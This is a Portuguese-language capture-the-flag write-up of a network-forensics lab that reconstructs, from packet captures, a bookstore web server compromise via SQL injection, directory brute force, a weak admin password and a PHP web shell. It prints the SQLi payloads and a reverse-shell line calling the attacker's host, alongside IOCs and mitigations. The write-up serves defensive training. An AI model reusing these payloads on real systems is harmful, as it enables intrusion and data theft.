# Writeup: CyberDefenders Web Investigation Lab

14/12/2026 · Andrey

## Resumo executivo

| Campo | Valor |
| --- | --- |
| Severidade | **Crítica** |
| Ativo afetado | Servidor web `73.124.22.98` (`bookworldstore.com`, Apache 2.4.52 / Ubuntu) |
| Origem | `111.224.250.131` (GeoIP: Shijiazhuang, China) |
| Janela observada | 15/03/2024, do reconhecimento até 12:24:17 GMT |
| Impacto | Vazamento de dados de clientes (tabela `customers`) e execução remota de comandos no servidor |

Em 15/03/2024 um único IP externo explorou uma SQL Injection no `search.php`, extraiu a tabela de clientes, descobriu o painel `/admin/` por brute force de diretórios, entrou com uma senha fraca e enviou um web shell PHP que abre um reverse shell na porta 443. O servidor deve ser tratado como comprometido e o caso envolve dados pessoais, então há impacto de LGPD.

## Objetivo

Reconstruir, apenas com um PCAP, como um servidor web foi comprometido: quem atacou, por qual vulnerabilidade entrou, quais dados acessou e como garantiu acesso ao servidor. As 9 perguntas do lab foram respondidas e a cadeia completa foi identificada: SQL Injection, extração da tabela `customers`, descoberta de `/admin/`, login com credencial fraca e upload de um web shell com reverse shell.

Lab: Web Investigation Lab (CyberDefenders, Network Forensics, nível Easy). Ferramentas: Wireshark, um serviço de GeoIP e CyberChef para URL decode.

## Contexto do lab e alvo

O cenário entrega o arquivo `WebInvestigation.pcap` (88.862 pacotes) com o tráfego de uma loja online de livros que foi invadida. Não há logs do servidor nem Event IDs: toda a investigação sai dos pacotes HTTP, que trafegam sem TLS.

| Item | Valor |
| --- | --- |
| Servidor web | `73.124.22.98`, porta 80, Apache/2.4.52 (Ubuntu) |
| Domínio | `bookworldstore.com` |
| Atacante | `111.224.250.131` |
| Data do ataque | 15/03/2024 (horários em GMT, como no cabeçalho `Date` das respostas) |
| Perguntas | 9, seguindo a ordem do ataque |

Figura 1: a página do lab, com as 9 perguntas e as máscaras de resposta.

![Página do lab com as 9 perguntas](images/fig01-lab.png)

## Vulnerabilidades

Quatro falhas encadeadas permitiram o comprometimento completo do servidor.

| Falha | Onde | Consequência |
| --- | --- | --- |
| SQL Injection (boolean e UNION-based) | Parâmetro `search` em `/search.php` | Leitura do banco, incluindo a tabela `customers` |
| Diretório administrativo exposto | `/admin/` acessível publicamente | Descoberto por brute force de diretórios |
| Credencial fraca | Login do painel `/admin/login.php` | Acesso com `admin:admin123!` |
| Upload sem validação | Formulário em `/admin/index.php`, arquivos salvos em `/admin/uploads/` | Execução de PHP arbitrário e reverse shell |

Fator agravante: o site usa HTTP sem TLS, então credenciais e dados trafegam em texto claro.

## Metodologia

A abordagem foi ir do geral para o específico: primeiro achar quem gerou volume anormal, depois usar esse IP como filtro fixo e seguir o ataque na ordem em que aconteceu.

1. Visão geral com `Statistics > Conversations` para achar o IP anômalo.
2. Enriquecimento do IP com GeoIP.
3. Filtro das requisições HTTP do atacante para achar o script alvo e os payloads.
4. Decodificação de URL para ler cada payload como o servidor leu.
5. Leitura das **respostas** do servidor, não só dos pedidos, para saber o que deu certo.
6. Filtro por código de status para isolar os acertos do brute force.
7. `Follow > HTTP Stream` nos POSTs para ler login e upload completos.

Filtros usados:

| Filtro | Para quê |
| --- | --- |
| `ip.addr == 111.224.250.131` | Todo o tráfego do atacante |
| `ip.src == 111.224.250.131 && http.request` | Só os pedidos HTTP do atacante, sem ruído de TCP |
| `http.request.uri contains "schema"` | Achar a consulta ao `INFORMATION_SCHEMA` |
| `http.response.code != 404 && ip.dst == 111.224.250.131` | Esconder os erros do brute force |
| `http.response.code == 301 && ip.dst == 111.224.250.131` | Diretórios encontrados |
| `http.request.method == "POST" && ip.src == 111.224.250.131` | Login e upload |

## Análise: identificação do atacante

### Q1: IP do atacante

**Resposta:** `111.224.250.131`

No início eu não sabia qual recurso das Estatísticas usar. Fui eliminando: Protocol Hierarchy mostra protocolos e não IPs, filtros exigem já saber o IP, e Follow Stream mostra uma conversa por vez. Sobrou `Statistics > Conversations`.

Na aba TCP apareceram 659 conversas, quase todas do mesmo IP para `73.124.22.98:80`. Três sinais de automação:

- Portas de origem subindo em sequência (32782, 32794, 32806...)
- Conversas quase idênticas, cerca de 211 pacotes e 69 kB cada
- Duração abaixo de meio segundo por conversa

O servidor é o lado com porta 80 fixa. Os dois IPs são públicos, então o tipo de IP não ajudava a separar quem é quem.

Figura 2: Conversations na aba TCP, com o volume repetitivo saindo de 111.224.250.131.

![Conversations na aba TCP](images/fig02-conversations.png)

### Q2: Cidade de origem

**Resposta:** `Shijiazhuang`

O PCAP não carrega localização, só IPs. Usei um serviço de GeoIP, que retornou Shijiazhuang, Hebei, China. O tamanho bate com a máscara de 12 caracteres.

Limitação: GeoIP mostra onde o bloco de IP está registrado, não onde a pessoa está. VPN, proxy ou VPS mudam o resultado. Serve para priorizar o alerta, não para atribuir autoria. Num SOC eu usaria fontes conhecidas como AbuseIPDB, que também mostra denúncias anteriores do IP.

Figura 3: consulta GeoIP do IP do atacante.

![Consulta GeoIP do IP do atacante](images/fig03-geoip.png)

### Q3: Script PHP vulnerável

**Resposta:** `search.php`

Com `ip.addr == 111.224.250.131` vi o atacante navegando no site (`/faq.php`) e depois chamando `/search.php?search=test+test`.

Meu primeiro raciocínio foi que `test+test` já era um payload. Estava errado: o `+` na URL é espaço, então é só o texto "test test". Isso é um **baseline**: o atacante manda um valor inofensivo para ver a resposta normal e depois comparar com as respostas dos payloads. O que prova a vulnerabilidade são as requisições seguintes no mesmo parâmetro, já com SQL.

Figura 4: primeiras requisições ao search.php, ainda com valor inofensivo.

![Primeiras requisições ao search.php](images/fig04-search-baseline.png)

## Análise: reconstrução do ataque

### Q4: Primeira tentativa de SQLi

**Resposta:** `/search.php?search=book and 1=1; -- -`

Filtrando os pedidos do atacante, a sequência no `search.php` ficou clara:

| Pacote | Payload decodificado | O que testava |
| --- | --- | --- |
| 325, 335 | `test test`, `war`, `book` | Baseline |
| 347 | `book'` | Quebra de sintaxe (aspa solta) |
| 357 | `book and 1=1; -- -` | Condição sempre verdadeira |
| 368 | `book and 1=2; -- -` | Condição sempre falsa, para comparar |
| 379 a 404 | variações com `OR 1=1` | Outras formas de bypass |
| 426 em diante | `ZscL=7696 AND 1=1 UNION ALL SELECT...` | Mudança de padrão: ferramenta automatizada |

Erro que cometi: decodifiquei como `1=1;-- -`, sem o espaço. O `%20` entre `;` e `--` também é espaço, e a máscara `*=*; -- -` mostra isso. Conferir o tamanho com a máscara virou hábito a partir daqui.

O `-- -` existe porque no MySQL o `--` só comenta se vier seguido de espaço, e espaços no fim da URL costumam ser cortados. O `-` final garante que o espaço sobreviva.

O pacote 347 (`book'`) já é uma sonda de injeção. O lab considera o 357 por ser o primeiro payload SQL completo.

Figura 5: sequência de payloads no search.php, do baseline até o início do sqlmap.

![Sequência de payloads SQLi](images/fig05-sqli-payloads.png)

### Q5: URI que leu os bancos disponíveis

**Resposta:**

```
/search.php?search=book' UNION ALL SELECT NULL,CONCAT(0x7178766271,JSON_ARRAYAGG(CONCAT_WS(0x7a76676a636b,schema_name)),0x7176706a71) FROM INFORMATION_SCHEMA.SCHEMATA-- -
```

Primeira tentativa errada: enviei a requisição do pacote 426 porque tinha `UNION` e `information_schema`. Não batia com a máscara, que começa com `book'` e não com `book&ZscL=`. Depois entendi que aquele pacote mistura XSS, SQLi, `xp_cmdshell` do SQL Server e path traversal num parâmetro inventado. Isso é o **teste de WAF do sqlmap**: ele manda algo obviamente malicioso para ver se algum filtro bloqueia. Também consultava `tables`, e a pergunta era sobre bancos.

No MySQL, a tabela `INFORMATION_SCHEMA.SCHEMATA` lista os bancos (schema e database são sinônimos). Com `http.request.uri contains "schema"` achei o pacote 1520.

| Trecho | Função |
| --- | --- |
| `book'` | Fecha a string da query original |
| `UNION ALL SELECT NULL, ...` | Cola um segundo SELECT no resultado |
| `schema_name FROM INFORMATION_SCHEMA.SCHEMATA` | Nome de todos os bancos |
| `JSON_ARRAYAGG(...)` | Junta os nomes numa linha só |
| `0x7178766271` e `0x7176706a71` | Marcadores do sqlmap em hex (`qxvbq`, `qvpjq`) para achar o resultado no HTML |
| `-- -` | Comenta o resto da query |

Figura 6: requisições UNION-based do sqlmap ao INFORMATION\_SCHEMA.

![Requisições ao INFORMATION_SCHEMA](images/fig06-information-schema.png)

### Q6: Tabela com dados dos usuários

**Resposta:** `customers`

A ordem do sqlmap é sempre bancos, tabelas, colunas e dados. Depois do pacote 1520 vêm as requisições que listam tabelas e despejam o conteúdo. O sqlmap codifica em hex os textos dentro do pedido (como o nome do banco no `WHERE`) para não precisar de aspas, e foi assim que vi `customers` nas requisições seguintes. Impacto: vazamento de dados pessoais dos clientes.

### Q7: Diretório descoberto

**Resposta:** `/admin/`

Aqui eu chutei `/admin/` e acertei, mas chute não é evidência. Refiz pelo método.

Na região a partir do pacote 67xx aparecem milhares de pedidos como `/schema`, `/schema.html`, `/schema.txt`, quase no mesmo milissegundo, todos com 404. É brute force de diretórios.

Primeiro tentei usar `http.request`, que mostra o pedido e não o código de resposta. O campo certo é `http.response.code`. A lógica: esconder os 404 e ver o que sobra. Como diretório existente no Apache responde 301 (redireciona `/admin` para `/admin/`), o filtro `http.response.code == 301 && ip.dst == 111.224.250.131` reduziu 88.862 pacotes a 4.

O pacote de resposta não mostra o caminho na coluna Info. No painel de detalhes, o campo `[Request URI]` liga a resposta ao pedido. Apliquei como coluna:

| Frame | Request URI | Leitura |
| --- | --- | --- |
| 7113 | `/admin` | Descoberto durante o brute force (pedido no frame 7107) |
| 22712 | `/css` | Pasta comum do site |
| 88650 | `/admin` | Atacante voltando ao painel |
| 88769 | `/admin/uploads` | Pasta onde o web shell foi salvo |

A resposta do frame 7113 traz `Location: http://bookworldstore.com/admin/`.

O filtro `== 301` funcionou aqui por ser Apache e o alvo ser diretório. Em outro cenário uma página escondida pode responder 200 ou 403, então o filtro mais completo é o `!= 404`.

Figura 7: detalhe da resposta 301 com o campo Request URI.

![Resposta 301 com Request URI /admin](images/fig07-request-uri.jpg)

Figura 8: as 4 respostas 301 com a coluna Request URI aplicada.

![Respostas 301 com coluna Request URI](images/fig08-respostas-301.png)

### Q8: Credenciais de login

**Resposta:** `admin:admin123!`

Com `http.request.method == "POST" && ip.src == 111.224.250.131` o primeiro POST que abri tinha `username=admin&password=admin`. Não batia com a máscara `*****:*********` (senha de 9 caracteres): era uma tentativa que falhou.

O POST certo para `/admin/login.php` traz `username=admin&password=admin123%21`. Decodificado, `%21` vira `!`. A prova de sucesso está na resposta: `302 Found` com `location: index.php`, seguido de um `GET /admin/index.php` que retorna 200 com o painel. Login às 12:17:34 GMT.

Figura 9: POST de login aceito, com o 302 para index.php.

![POST de login aceito com 302](images/fig09-login.png)

### Q9: Script malicioso enviado

**Resposta:** `NVri2vhp.php`

Achei este antes da Q8, por acaso, abrindo os POSTs. Às 12:24:17 GMT o atacante enviou um arquivo pelo formulário de upload do painel:

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/"111.224.250.131"/443 0>&1'");?>
```

O servidor respondeu `The file NVri2vhp.php has been uploaded.`

| Trecho | Função |
| --- | --- |
| `exec(...)` | O PHP executa um comando no sistema |
| `bash -i` | Abre um shell interativo |
| `>& /dev/tcp/111.224.250.131/443` | Envia o shell para o atacante na porta 443 |
| `0>&1` | Liga a entrada, para o atacante digitar comandos |

É um **reverse shell**: o servidor conecta no atacante, porque tráfego de saída costuma passar pelo firewall. A porta 443 se mistura com HTTPS normal.

Detalhes do pedido que contam a história:

- `Content-Type: application/x-php` foi aceito sem validação
- O User-Agent agora é Firefox, não sqlmap: o atacante passou para ação manual no navegador
- O cookie `PHPSESSID` mostra que ele já estava autenticado, o que me levou de volta à Q8

Figura 10: requisição de upload do web shell e a resposta do servidor.

![Upload do web shell NVri2vhp.php](images/fig10-upload-webshell.png)

## Payloads observados e filtros usados

Payloads do atacante, já decodificados, na ordem em que apareceram:

```
# Baseline e sonda
/search.php?search=test test
/search.php?search=book'

# SQLi booleana manual
/search.php?search=book and 1=1; -- -
/search.php?search=book and 1=2; -- -

# Enumeração de bancos (sqlmap)
/search.php?search=book' UNION ALL SELECT NULL,CONCAT(0x7178766271,JSON_ARRAYAGG(CONCAT_WS(0x7a76676a636b,schema_name)),0x7176706a71) FROM INFORMATION_SCHEMA.SCHEMATA-- -

# Login
POST /admin/login.php
username=admin&password=admin123!

# Web shell (NVri2vhp.php)
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/"111.224.250.131"/443 0>&1'");?>
```

Filtros de Wireshark que resolveram cada etapa:

```
ip.src == 111.224.250.131 && http.request
http.request.uri contains "schema"
http.response.code != 404 && ip.dst == 111.224.250.131
http.response.code == 301 && ip.dst == 111.224.250.131
http.request.method == "POST" && ip.src == 111.224.250.131
```

## Resultado e linha do tempo

O servidor foi totalmente comprometido em 15/03/2024: dados de clientes vazaram via SQLi e o atacante ganhou execução de comandos com um web shell.

```mermaid
flowchart LR
    A["Reconhecimento<br/>faq.php e search.php<br/>baseline test test"] --> B["SQLi manual<br/>book' e 1=1 contra 1=2<br/>pacotes 347 a 404"]
    B --> C["SQLi com sqlmap<br/>teste de WAF e UNION<br/>SCHEMATA até customers"]
    C --> D["Brute force de pastas<br/>milhares de 404<br/>/admin 301 às 12:12:19"]
    D --> E["Login no painel<br/>admin:admin falhou<br/>admin123! às 12:17:34"]
    E --> F["Web shell<br/>NVri2vhp.php 12:24:17<br/>reverse shell na 443"]
```

*Cadeia do ataque: 6 etapas, 15/03/2024*

A fase automatizada (sqlmap e brute force) gerou quase todo o volume do PCAP; login e upload foram manuais, pelo Firefox. Horários em GMT, do cabeçalho `Date` das respostas.

## Indicadores de comprometimento (IOCs)

| Tipo | Indicador | Contexto |
| --- | --- | --- |
| IP | `111.224.250.131` | Origem de todo o ataque e destino do reverse shell |
| IP:porta | `111.224.250.131:443/tcp` | Conexão de saída do reverse shell (TCP puro, sem TLS) |
| Arquivo | `NVri2vhp.php` | Web shell enviado para `/admin/uploads/` |
| Conteúdo | `bash -i >& /dev/tcp/111.224.250.131/443 0>&1` | Payload dentro do web shell |
| URI | `/search.php?search=` com `UNION`, `INFORMATION_SCHEMA` ou `-- -` | SQL Injection |
| Padrão | `0x7178766271` e `0x7176706a71` na URI | Marcadores hexadecimais do sqlmap |
| Padrão | Parâmetro aleatório com XSS, `xp_cmdshell` e `../../etc/passwd` juntos (ex.: `ZscL=`) | Teste de WAF do sqlmap |
| Comportamento | Rajada de 404 seguida de 301 em `/admin` | Brute force de diretórios |
| Conta | `admin` no `/admin/login.php` | Credencial comprometida (`admin123!`) |

## Mapeamento MITRE ATT&CK

| Tática | Técnica | Evidência no PCAP |
| --- | --- | --- |
| Reconnaissance | T1595.003 Active Scanning: Wordlist Scanning | Milhares de pedidos com 404 e acerto em `/admin` (frame 7113) |
| Initial Access | T1190 Exploit Public-Facing Application | SQL Injection no parâmetro `search` (pacotes 357 e 1520) |
| Credential Access | T1110.001 Brute Force: Password Guessing | `admin:admin` falhou antes de `admin:admin123!` |
| Initial Access / Persistence | T1078 Valid Accounts | Login aceito no painel às 12:17:34 (302 para `index.php`) |
| Persistence | T1505.003 Server Software Component: Web Shell | Upload de `NVri2vhp.php` às 12:24:17 |
| Execution | T1059.004 Command and Scripting Interpreter: Unix Shell | `bash -i` dentro do web shell |
| Command and Control | T1571 Non-Standard Port | Shell em TCP puro na porta 443, que costuma ser HTTPS |

## Escalação para o N2

Ticket que eu abriria como analista N1:

> **Severidade crítica.** Servidor web `73.124.22.98` comprometido por `111.224.250.131`. Confirmados: SQL Injection com extração da tabela `customers`, login no `/admin/` com credencial fraca e upload do web shell `NVri2vhp.php` com reverse shell para `111.224.250.131:443`. **Não confirmado:** se o shell chegou a conectar e quais comandos foram executados.

Ações recomendadas, em ordem:

1. Isolar o servidor da rede, preservando memória e disco para perícia.
2. Bloquear `111.224.250.131` no firewall e no WAF.
3. Procurar conexões de saída do servidor para `111.224.250.131:443` após 12:24:17 (`tcp.port == 443` no PCAP e logs do firewall) para confirmar se o shell executou.
4. Remover `NVri2vhp.php` e procurar outros `.php` novos em `/admin/uploads/` e no diretório web.
5. Trocar a senha do `admin` e invalidar as sessões ativas.
6. Acionar o DPO: a tabela `customers` contém dados pessoais, o que pode exigir comunicação pela LGPD.

## Lições aprendidas

A maior lição: a resposta do servidor importa tanto quanto o pedido. Quase todos os meus erros vieram de olhar só o que o atacante mandou.

| Erro | Correção |
| --- | --- |
| Tratei `test+test` como payload | Era baseline; o `+` é espaço |
| Decodifiquei `1=1;-- -` sem o espaço | `%20` também vira espaço; conferir com a máscara |
| Usei o teste de WAF do sqlmap como resposta da Q5 | Comparar o começo com a máscara e ler o que a query consulta |
| Chutei `/admin/` | Provar com filtro de status e `[Request URI]` |
| Usei `http.request` para ver respostas | O campo da resposta é `http.response.code` |
| Peguei `admin:admin` como credencial | Era tentativa falha; o login certo responde 302 |

Conceitos que fixei:

- **Conversations** encontra volume anormal sem saber o que procurar
- **GeoIP** localiza o registro do IP, não a pessoa
- **Boolean SQLi**: comparar `1=1` com `1=2` prova a injeção
- **`information_schema`**: bancos, depois tabelas, depois colunas
- **Marcadores hex** (`0x71...`) identificam o sqlmap
- **Brute force de diretórios**: 404 é erro, 301, 200 e 403 são acertos
- **302 após POST de login** indica autenticação aceita
- **Reverse shell na 443** disfarça a conexão de saída como HTTPS

Frase de detecção, estilo entrevista de SOC:

> Identifiquei o atacante pelo volume anormal de conexões HTTP de um único IP externo. Ele explorou SQL Injection no `search.php` com sqlmap, extraiu a tabela `customers`, descobriu `/admin/` por brute force de diretórios, autenticou com credencial fraca e subiu um web shell PHP que abria reverse shell na porta 443.

## Mitigação

Cada etapa da cadeia tinha um controle que teria interrompido o ataque.

| Etapa | Mitigação | Detecção |
| --- | --- | --- |
| SQL Injection | Prepared statements no `search.php`; usuário do banco sem acesso ao `information_schema` além do necessário | WAF com regras para `UNION`, `information_schema` e marcadores do sqlmap |
| Brute force | Rate limit por IP; `/admin/` restrito por IP ou VPN | Alerta para pico de 404 vindos do mesmo IP |
| Login | Senha forte, bloqueio após tentativas, MFA no painel | Alerta para várias falhas seguidas de sucesso |
| Upload | Validar extensão, tipo e conteúdo; renomear arquivos; desativar execução de PHP em `/admin/uploads/` | Monitorar arquivos `.php` novos no diretório web |
| Reverse shell | Bloquear conexões de saída do servidor web que não sejam necessárias | Alerta para o processo do Apache abrindo conexão de saída |
| Transporte | HTTPS em todo o site | Não se aplica |

## Notas finais

Lab concluído com 9 de 9 respostas. O que mais pesou não foi saber filtros prontos, foi o hábito de conferir cada resposta contra a máscara e contra a resposta do servidor antes de submeter.

Pontos que ficaram em aberto para uma próxima análise do mesmo PCAP:

- Confirmar no tráfego da porta 443 (`tcp.port == 443`) se o reverse shell conectou e quais comandos o atacante rodou
- Confirmar pelo User-Agent qual ferramenta fez o brute force de diretórios, em vez de supor pelo padrão

O PCAP contém um web shell. Qualquer exportação de objetos HTTP deve ser feita em VM isolada.
